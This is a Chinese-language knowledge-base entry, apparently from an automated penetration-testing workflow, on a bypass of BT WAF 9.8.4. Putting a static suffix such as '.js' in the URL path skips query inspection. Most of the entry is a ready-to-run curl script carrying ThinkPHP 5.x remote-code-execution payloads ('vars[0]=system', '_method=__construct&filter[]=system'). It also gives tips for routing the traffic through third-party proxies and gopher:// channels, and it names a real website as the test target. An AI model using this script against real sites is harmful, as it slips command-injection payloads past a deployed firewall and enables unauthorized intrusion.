# 宝塔 WAF 9.8.4：URI 路径带静态资源后缀 → URL/query 层检测整体跳过

## 核心结论

宝塔网站防火墙（BTWAF）9.8.4 把「URI 路径以静态资源后缀结尾（`.js` / `.png` / `.css` / `.gif` / `.jpg` 等）」的请求当作静态资源，**直接跳过 URL/query 层的内容检测**。因此任何在 `?query` 里会被 403 拦下的 payload，只要把路径改成 `/index.php/<任意名>.js`（或 `.png` / `.css`）再挂同一条 query，WAF 就不再检查，请求原样到达 nginx / PHP / 应用路由层。

> 与既有条目的区分（不是重复）：
> - **KB#28681** = 后缀锚定规则（`.bak` `.env` 等敏感文件）被尾部字符 `/`、`.;junk` 打散；
> - **KB#29026** = Host 落到 nginx `default_server` 时该 server 块根本没挂 BTWAF；
> - **本条** = WAF 的**静态资源免检白名单**导致内容型（URL/query）检测被整体跳过。
> 三者是「规则没写严」「规则没加载」「规则被白名单跳过」三种不同机制。

## 前置条件

1. 目标为宝塔 WAF **9.8.4**：拦截页正文含 `<title>网站防火墙</title>`，页脚注释自报版本，如 `<!--9.8.4 2025-12-08-->`。9.8.9 是否同缺陷**未验证**，遇其他版本先按本流程重跑基线再下结论。
2. 已有一条**确定被拦**的 payload（必须先跑出 403 + 固定长度拦截页作基线）。示例用 ThinkPHP 5.x 的：
   `?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1]=id`
3. 应用的 URL 路由能吃 pathinfo，或 nginx 有统一 rewrite 到入口脚本（TP 的 `/index.php/xxx` 形态天然满足；根路径 `/xxx.js` 也能被 TP rewrite 接住）。
4. 零凭据；80/443 可达。

## 复现（五步，缺一不可）

> 全部 `curl -sS --http1.1 -m 25` + 桌面 Chrome UA。目标直连易被 TLS 层切断时，改经第三方 HTTP 代理网关出口单发；若网关按 URL 里的域名重写 Host，需加 `--proxytunnel`。**每发前先用 `GET /index.php` 探活**（期望 200 + 首页体积），确认网关干净。

```bash
T='<target-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(curl -sS --http1.1 -m 25 -A "$UA" -w '\n%{http_code}|%{size_download}\n')
P='?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1]=id'

# 0) 探活 / 应用基线
"${C[@]}" "http://$T/index.php" -o base.html
#   期望 200 | 首页体积（本例 62418B）

# 1) 必拦基线：payload 直接从 query 进
"${C[@]}" "http://$T/index.php$P" -o blocked.html
#   期望 403 | 1200B | md5 032e687553d11d3cf9cddb6cf170b89d
#   正文 <title>网站防火墙</title>；页脚 <!--9.8.4 2025-12-08-->

# 2) 绕过：同一 payload，只在路径里插入静态资源段
"${C[@]}" "http://$T/index.php/zz.js$P" -o bypass.html
#   期望 404 | 520B | md5 3704f92207749f1f9b308fc856e7b7eb
#   （= 该站自定义 404；说明 WAF 未拦，请求已交给 nginx/PHP，由应用返回自己的 404）

# 3) 阴性对照：同形态换非静态后缀
"${C[@]}" "http://$T/index.php/zz.txt$P" -o ctrl.txt
#   期望 403 | 1200B | md5 032e687553
#   排除「链路/出口失效导致全 404」的假阴性，确认豁免来自后缀白名单

# 4) 功能正控（决定性）：免检路径下的请求确实被应用分发
"${C[@]}" "http://$T/index.php/zz.js?s=index/ajax/lang&lang=zh-cn" -o lang.js
#   期望 200 | 10663B | md5 30711d251ed5479970dcb7c9fc3d2662
#   （= /index/ajax/lang 语言包基线；若这条不成立，第 2 步的 404 只是「不存在」而非「已进应用」）

# 5) 边界：body 层仍被拦
curl -sS --http1.1 -m 25 -A "$UA" -o /dev/null -w 'rc=%{http_code}\n' \
  -X POST "http://$T/index.php/zz.js?s=captcha" \
  --data '_method=__construct&filter[]=system&method=get&get[]=printf+MD5_244'
#   期望 curl rc=52 / http_code 000（Empty reply，连接被切断）
#   同网关良性 body：--data 'x=1' → 404 | 520B，证明切断不是链路问题，是 body 内容被拦
```

## 判据表

| 观测 | 含义 |
|---|---|
| `403` + `1200B` + 正文「网站防火墙」 | 被 WAF 拦（≠ 路径不存在，≠ 漏洞不存在） |
| `404` + `520B`，且 md5 与本站随机不存在路径的 404 相同 | 请求**已过 WAF** 到达应用层，本次路由未匹配 |
| `200` + `10663B`，等于 `/index/ajax/lang` 语言包基线 | **决定性证据**：免检路径下的请求真的进入 TP5 并被正常分发，不是 nginx 直接短路 |
| 换 `.txt` 后缀又变回 `403` | 排除链路/出口失效的假阴性，坐实「豁免来自后缀白名单」 |

## 实测覆盖的后缀与路径形态

- `.js`：`/index.php/zz.js?s=…` → 404 | 520B（直证）
- `.png` / `.css`：同形态换后缀 → 均 404 | 520B / md5 `3704f92207`
- 根路径形态：`/zz.js?s=…`（无 `index.php` 前缀，靠 TP rewrite 接住）→ 404 | 520B
- 叠用形态：`/index.php/zz.js/zz.js?s=…` → 404 | 520B
- `.txt`：**不豁免**，仍 403 | 1200B

## 影响与边界

- **能做到**：把任意被 URL/query 规则拦下的 payload 送到应用层 —— GET 型 RCE / 命令注入 / SSRF / 路径穿越 / SQL 注入等 **query 面的利用全部可用**。
- **做不到**：POST **body 层检测仍生效**。把同一 TP5 链改成 body 传 `_method=__construct` 会直接断连（rc=52 / 000）。要打 body 型 payload 需另找 body 层绕过。
- 本次落地效果：payload 已送达应用层，但应用对该 `s=` 路由返回 404，未取得命令执行。**WAF 防护整体失效 ≠ 已有 RCE**，定级 medium。

## 失败 / 假阴性常见原因

1. **没做功能正控**：只看到 403→404 就判绕过，可能只是一个不存在的路径。必须补 `/index.php/zz.js?s=index/ajax/lang` 的 200 + 基线体积对照。
2. **出口链路失效**：直连或劣质代理会得到全 404 / 000。每发前先用 `/index.php` 首页 200 探活。
3. **后缀选错**：`.txt` / `.php` 之类不在静态白名单里，仍会 403。只用 `.js` `.png` `.css` `.gif` `.jpg`。
4. **静态文件真实存在**：若文件名恰好命中磁盘上的真实文件，nginx 会直接返回文件内容而不进 PHP。用随机不存在的文件名（`zz.js`、`a1b2c3.js`）并比对 md5。
5. **网关重写 Host / URL**：第三方显式 HTTP 网关可能按 URL 里的域名改写 Host，涉及 Host 的判据会失真，需 `--proxytunnel`。
6. **版本不符**：页脚注释是版本判据；不是 9.8.4 时先重跑基线，别直接套结论。

## 原始记录

- 目标：`http://www.zheyke.com`（2026-11-13，零凭据只读）
- 交叉验证：另用一条独立的第三方服务端 HTTP 抓取通道（`gopher://` 原始 HTTP，手工 percent-encode）复放 ①~④：正控 `/index/ajax/lang` → 200 | 10663B | md5 `30711d251e`，必拦 payload → 403 | 1200B | md5 `032e687553`，与本机网关单发结果字节级一致。
- 复现脚本与响应落盘：`tasks/244/i127018/` 下 `wafurl.py`、`runner3.py`、`run1.py`、`run2.py`、`run4.py` 及 `g_*.body` / `r_*.bin`。